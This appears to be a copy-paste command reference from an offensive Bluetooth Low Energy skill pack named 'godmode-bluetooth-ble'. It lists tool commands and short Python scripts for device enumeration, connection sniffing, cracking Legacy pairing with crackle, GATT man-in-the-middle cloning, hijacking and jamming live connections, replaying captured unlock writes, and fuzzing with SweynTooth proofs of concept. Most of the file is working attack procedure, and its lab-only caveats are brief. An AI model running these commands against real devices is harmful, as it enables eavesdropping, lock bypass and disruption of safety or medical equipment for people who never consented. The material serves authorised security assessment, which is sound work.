# BLE Command Arsenal — `godmode-bluetooth-ble`

Exhaustive, copy-paste command set for the full BLE assessment lifecycle — GATT enumeration, advertising/connection sniffing, LE Legacy decryption, MitM/clone, hijack, replay, and link-layer fuzzing. Authorized/owned-lab targets only; attack only sanctioned peripherals; never actuate a real lock/medical device beyond the minimal authorized PoC. `SKILL.md` holds the curated subset and the pairing decision table — this file is the long tail. Match the sniffer to the target's BLE version/PHY or you capture nothing.

Legend: `<MAC>` = peripheral BD_ADDR, `<IRK>` = identity resolving key (hex), `/dev/ttyACM0` = sniffer serial, `<AA>` = access address.

---

## 0. Hardware → capability map (pick the right radio)

| Tool | Hardware | BLE versions / PHY | Sniff | Jam | Hijack | Inject |
|---|---|---|---|---|---|---|
| **Sniffle** (NCC) | TI CC1352 / CC26x2 (SONOFF, CatSniffer, LAUNCHXL) | 4.x + **BLE 5**: 1M, **2M**, **Coded** (long-range) | ✓ follows hops/PHY/chan-map | ✗ | ✗ | ✗ |
| **nRF Sniffer** | Nordic nRF52840 dongle | 4.x / 5 (1M/2M) | ✓ (Wireshark extcap) | ✗ | ✗ | ✗ |
| **btlejack** | nRF51822 / BBC micro:bit (×3 = all data chans) | **1M uncoded only**, no chan-map updates | ✓ | ✓ | ✓ connection hijack | partial |
| **Mirage** | nRF52840 (ButteRFly firmware) | 4.x/5 | ✓ | ✓ | ✓ | ✓ **InjectaBLE** into live connection |
| **Ubertooth One** | Ubertooth | 4.x + BR/EDR survey | ✓ (older) | ✗ | ✗ | ✗ |

Rule of thumb: BLE 5 **2M/Coded PHY** → Sniffle or nRF52840 (Ubertooth/nRF51/btlejack miss these). Need to inject/hijack a live link → Mirage (InjectaBLE) or btlejack. LESC (ECDH) link → passive sniffing is useless; pivot to active MitM or the app layer.

## 1. Discovery & advertising scan

```bash
# BlueZ interactive
sudo bluetoothctl                     # > scan on ; > devices ; > info <MAC>
sudo hcitool lescan --duplicates      # legacy, fast; shows addr + name
sudo btmgmt find                      # mgmt-API scan (LE + BR/EDR)

# bettercap BLE module
sudo bettercap -eval "ble.recon on; ble.show"          # table of peers + service UUIDs
sudo bettercap -eval "ble.recon on; ble.enum <MAC>"    # connect + enumerate services

# raw advertising capture to decode manufacturer data / service UUIDs / flags
sudo btmon                            # live HCI trace (pairing, adv, ATT) — invaluable
```

Record the **address type** (public / static-random / RPA / non-resolvable) — it decides trackability. An RPA rotates and is only resolvable with the IRK.

## 2. GATT enumeration (full tree)

```bash
# gatttool (legacy BlueZ; deprecated but still works for quick walks)
gatttool -b <MAC> -I                  # interactive: connect; primary; characteristics; char-desc
gatttool -b <MAC> --characteristics
gatttool -b <MAC> --char-read -a 0x002a           # read a handle
gatttool -b <MAC> --char-write-req -a 0x0025 -n 01 # write a value (test unauthenticated write)

# bleak (cross-platform Python, scriptable — the modern default)
python3 - <<'PY'
import asyncio
from bleak import BleakClient, BleakScanner
async def main():
    d = await BleakScanner.find_device_by_address("AA:BB:CC:DD:EE:FF", timeout=15)
    async with BleakClient(d) as c:
        for s in c.services:
            print("SVC", s.uuid)
            for ch in s.characteristics:
                print("  CHR", ch.uuid, ch.properties)
                if "read" in ch.properties:
                    try: print("    VAL", bytes(await c.read_gatt_char(ch.uuid)))
                    except Exception as e: print("    (gated)", e)
                for de in ch.descriptors:
                    print("    DSC", de.uuid)
asyncio.run(main())
PY
```

- **nRF Connect** (mobile/desktop) is the fastest interactive explorer — clone, read/write, subscribe to notifications, log the tree.
- For each characteristic note **properties** (read/write/write-no-response/notify/indicate) and whether access returns `Insufficient Authentication/Encryption` (security-gated) vs just works (**unauthenticated — high value**).

## 3. Sniffing

```bash
# Sniffle (TI CC1352/CC26x2) — follows a device incl. BLE5 2M/Coded, PCAP out
python3 sniff_receiver.py -s /dev/ttyACM0 -o cap.pcap -m AA:BB:CC:DD:EE:FF
python3 sniff_receiver.py -s /dev/ttyACM0 -i <IRK> -o cap.pcap      # resolve+follow an RPA device
python3 sniff_receiver.py -s /dev/ttyACM0 -e -o cap.pcap            # capture on extended-adv (BLE5)
python3 sniff_receiver.py -s /dev/ttyACM0 -l -o cap.pcap            # long-range (Coded PHY)

# nRF Sniffer (nRF52840) -> Wireshark extcap: select the device in the toolbar dropdown
# (install the nRF Sniffer capture plugin; pick "nRF Sniffer for Bluetooth LE" interface)

# btlejack (nRF51 / micro:bit)
btlejack -s                        # scan for existing connections (access addresses)
btlejack -c AA:BB:CC:DD:EE:FF      # sniff new connections to a device
btlejack -f 0x9c68fd30             # follow a connection by its access address

# Mirage (nRF52840 ButteRFly) — modular sniff/MitM/inject
# syntax: mirage <module>[|<module>...] PARAM=value ...   (pipes chain modules; params are separate args)
sudo mirage ble_sniff INTERFACE=microbit0 SNIFFING_MODE=newConnections TARGET=AA:BB:CC:DD:EE:FF PCAP_FILE=conn.pcap
```

Open captures in Wireshark (BLE dissectors). If an **LE Legacy pairing** was captured, decrypt it (next section).

## 4. LE Legacy decryption (crackle)

```bash
# Just Works legacy: TK = 0 -> LTK derivable from the sniffed pairing -> full decrypt
crackle -i ble-pairing.pcap -o decrypted.pcap
# Passkey-Entry legacy: TK is a 6-digit value -> crackle brute-forces it offline
crackle -i ble-pairing.pcap -o decrypted.pcap            # auto-detects TK=0 vs brute
# supply a known LTK to decrypt an already-bonded session
crackle -i session.pcap -l <LTK-hex> -o decrypted.pcap
```

LESC (ECDH P-256) pairings are **not** crackable this way — don't waste time; go active.

## 5. MitM / clone / proxy (gattacker, Mirage)

```bash
# gattacker (Node) — clone the real peripheral's GATT, re-advertise to the victim central
export GATTACKER_CENTRAL=hci0 GATTACKER_PERIPHERAL=hci1
node scan.js                                    # discover; saves advertisement + services JSON
node ws-slave.js                                # central side, bound to the REAL device
node advertise.js -a devices/AA-BB-CC-DD-EE-FF  # clone advertises to the victim central
# traffic: victim-central <-> clone <-> real-peripheral; read/modify every GATT op in between

# Mirage GATT MitM (slave+master chaining)
sudo mirage ble_mitm INTERFACE1=hci0 INTERFACE2=hci1 TARGET=AA:BB:CC:DD:EE:FF   # INTERFACE1 must allow BD_ADDR change
```

Works whenever the app enforces **no transport authentication** (the common case).

## 6. Hijack & live injection

```bash
# btlejack: take over an active connection (hijack central role), optionally jam to force it
btlejack -f 0x9c68fd30 -t              # follow + hijack an existing connection
btlejack -f 0x9c68fd30 -j              # jam the connection (force reconnect -> re-sniff pairing)

# Mirage InjectaBLE: inject arbitrary LL packets into an ESTABLISHED connection
# (implemented in ble_sniff on a ButteRFly nRF52840 interface, not a separate module)
sudo mirage ble_sniff INTERFACE=butterfly0 SNIFFING_MODE=newConnections TARGET=AA:BB:CC:DD:EE:FF HIJACKING_MASTER=yes  # take central role
sudo mirage ble_sniff INTERFACE=butterfly0 SNIFFING_MODE=newConnections TARGET=AA:BB:CC:DD:EE:FF MITMING=yes        # InjectaBLE MitM
```

## 7. Replay & unauthenticated writes (the #1 real-world finding)

```bash
# capture a legitimate command write (unlock/set-state), then replay it; if no nonce/counter it re-executes
# bleak replay of a captured write:
python3 - <<'PY'
import asyncio; from bleak import BleakClient
CMD_UUID="0000xxxx-0000-1000-8000-00805f9b34fb"; PAYLOAD=bytes.fromhex("a1b2c3")
async def m():
    async with BleakClient("AA:BB:CC:DD:EE:FF") as c:
        await c.write_gatt_char(CMD_UUID, PAYLOAD, response=True)   # does it re-execute?
asyncio.run(m())
PY
# direct write to sensitive characteristics to test missing authN/authZ (config/firmware/actuate)
```

## 8. Link-layer / ATT fuzzing (SweynTooth class — LAB ONLY)

```bash
# SweynTooth PoCs fuzz LL/ATT PDUs -> crash/deadlock/security bypass on vulnerable SoCs
# (Cypress/NXP/Dialog/TI/Microchip/STM/Telink). Crashes can BRICK safety/medical devices.
git clone https://github.com/Matheus-Garbelini/sweyntooth_bluetooth_low_energy_attacks
# run the per-CVE PoC scripts against a LAB device only, with a controllable nRF52840
```

## 9. Reconnection spoofing (BLESA)

```bash
# Test whether the central re-authenticates the peripheral on reconnect.
# Stand up a spoofed peripheral (same address/GATT) and feed forged data on reconnect;
# a BLESA-vulnerable central accepts it without re-auth. Use gattacker/Mirage clone + reconnect.
```

---

## Tool index

- Sniffle — https://github.com/nccgroup/Sniffle
- nRF Sniffer — https://www.nordicsemi.com/Products/Development-tools/nRF-Sniffer-for-Bluetooth-LE
- btlejack — https://github.com/virtualabs/btlejack
- Mirage (InjectaBLE) — https://github.com/RCayre/mirage
- gattacker — https://github.com/securing/gattacker
- bleak — https://github.com/hbldh/bleak
- crackle — https://github.com/mikeryan/crackle
- Ubertooth — https://github.com/greatscottgadgets/ubertooth
- SweynTooth PoCs — https://github.com/Matheus-Garbelini/sweyntooth_bluetooth_low_energy_attacks
- BSAM methodology (Tarlogic) — https://tarlogic.com/bsam/
